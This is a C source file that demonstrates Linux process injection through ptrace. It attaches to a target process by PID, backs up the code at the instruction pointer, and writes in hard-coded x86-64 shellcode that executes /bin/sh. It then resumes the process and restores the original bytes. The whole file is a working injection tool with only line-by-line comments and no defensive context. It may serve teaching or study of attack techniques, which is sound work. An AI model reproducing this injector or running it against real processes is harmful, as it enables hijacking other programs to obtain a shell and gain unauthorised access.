/*
 * injector.c
 * Demonstrates Linux process injection using ptrace
 */

#include <stdio.h>      // Line 1: Include standard I/O library
#include <stdlib.h>     // Line 2: Include standard library 
#include <string.h>     // Line 3: Include string library
#include <sys/ptrace.h> // Line 4: Include ptrace functionality
#include <sys/types.h>  // Line 5: Include system types
#include <sys/wait.h>   // Line 6: Include wait functions
#include <sys/user.h>   // Line 7: Include user structs for register access
#include <unistd.h>     // Line 8: Include UNIX standard library

// Read memory from the target process
void read_mem(pid_t target_pid, long addr, char *buffer, int len) {  // Line 11
  union data_chunk {    // Line 12: Define a union for data conversion
    long val;           // Line 13: Storage for ptrace return value
    char bytes[sizeof(long)];  // Line 14: Byte array for memory access
  } chunk;
  
  int i = 0;            // Line 17: Initialize counter
  // Read full chunks of size sizeof(long)
  while (i < len / sizeof(long)) {  // Line 19: Loop through memory in chunks
    chunk.val = ptrace(PTRACE_PEEKDATA, target_pid, addr + i * sizeof(long), NULL);  // Line 20: Read memory
    memcpy(buffer + i * sizeof(long), chunk.bytes, sizeof(long));  // Line 21: Copy to buffer
    i++;                // Line 22: Increment counter
  }
  
  // Handle any remaining bytes
  int remaining = len % sizeof(long);  // Line 26: Calculate remaining bytes
  if (remaining) {      // Line 27: If there are remaining bytes
    chunk.val = ptrace(PTRACE_PEEKDATA, target_pid, addr + i * sizeof(long), NULL);  // Line 28: Read memory
    memcpy(buffer + i * sizeof(long), chunk.bytes, remaining);  // Line 29: Copy to buffer
  }
}

// Write memory to the target process
void write_mem(pid_t target_pid, long addr, char *buffer, int len) {  // Line 34
  union data_chunk {    // Line 35: Define a union for data conversion
    long val;           // Line 36: Storage for ptrace value
    char bytes[sizeof(long)];  // Line 37: Byte array for memory access
  } chunk;
  
  int i = 0;            // Line 40: Initialize counter
  // Write full chunks of size sizeof(long)
  while (i < len / sizeof(long)) {  // Line 42: Loop through memory in chunks
    memcpy(chunk.bytes, buffer + i * sizeof(long), sizeof(long));  // Line 43: Copy from buffer
    ptrace(PTRACE_POKEDATA, target_pid, addr + i * sizeof(long), chunk.val);  // Line 44: Write memory
    i++;                // Line 45: Increment counter
  }
  
  // Handle any remaining bytes
  int remaining = len % sizeof(long);  // Line 49: Calculate remaining bytes
  if (remaining) {      // Line 50: If there are remaining bytes
    memcpy(chunk.bytes, buffer + i * sizeof(long), remaining);  // Line 51: Copy from buffer
    ptrace(PTRACE_POKEDATA, target_pid, addr + i * sizeof(long), chunk.val);  // Line 52: Write memory
  }
}

int main(int argc, char *argv[]) {  // Line 56: Main function
  if (argc != 2) {      // Line 57: Check arguments
    printf("Usage: %s <target_pid>\n", argv[0]);  // Line 58: Print usage
    return 1;           // Line 59: Exit with error
  }

  pid_t target_pid = atoi(argv[1]);  // Line 62: Convert PID argument
  
  // Shellcode that executes /bin/sh
  char payload[] = "\x48\x31\xf6\x56\x48\xbf\x2f\x62\x69\x6e\x2f\x2f\x73\x68\x57\x54\x5f\x6a\x3b\x58\x99\x0f\x05";  // Line 65
  int payload_len = sizeof(payload) - 1;  // Line 66: Calculate payload length
  char original_code[payload_len];  // Line 67: Buffer for original code

  struct user_regs_struct target_regs;  // Line 69: Structure for registers

  // Step 1: Attach to the target process
  printf("Attaching to process %d\n", target_pid);  // Line 72: Print status
  if (ptrace(PTRACE_ATTACH, target_pid, NULL, NULL) == -1) {  // Line 73: Attach to process
    perror("Failed to attach");  // Line 74: Print error
    return 1;           // Line 75: Exit with error
  }
  waitpid(target_pid, NULL, 0);  // Line 77: Wait for process to stop

  // Step 2: Get the current registers
  printf("Reading process registers\n");  // Line 80: Print status
  ptrace(PTRACE_GETREGS, target_pid, NULL, &target_regs);  // Line 81: Get registers

  // Step 3: Backup the original code at RIP
  printf("Backing up target memory\n");  // Line 84: Print status
  read_mem(target_pid, target_regs.rip, original_code, payload_len);  // Line 85: Backup code

  // Step 4: Inject the payload
  printf("Injecting payload\n");  // Line 88: Print status
  write_mem(target_pid, target_regs.rip, payload, payload_len);  // Line 89: Write shellcode

  // Step 5: Resume execution to trigger our injected code
  printf("Hijacking process execution\n");  // Line 92: Print status
  ptrace(PTRACE_CONT, target_pid, NULL, NULL);  // Line 93: Continue execution

  // Wait for the payload to execute
  wait(NULL);  // Line 96: Wait for signal from child

  // Step 6: Restore the original code
  printf("Restoring original process memory\n");  // Line 99: Print status
  write_mem(target_pid, target_regs.rip, original_code, payload_len);  // Line 100: Restore code

  // Step 7: Detach from the process
  printf("Detaching from process\n");  // Line 103: Print status
  ptrace(PTRACE_DETACH, target_pid, NULL, NULL);  // Line 104: Detach from process

  printf("Injection complete\n");  // Line 106: Print completion
  return 0;  // Line 107: Exit successfully
}
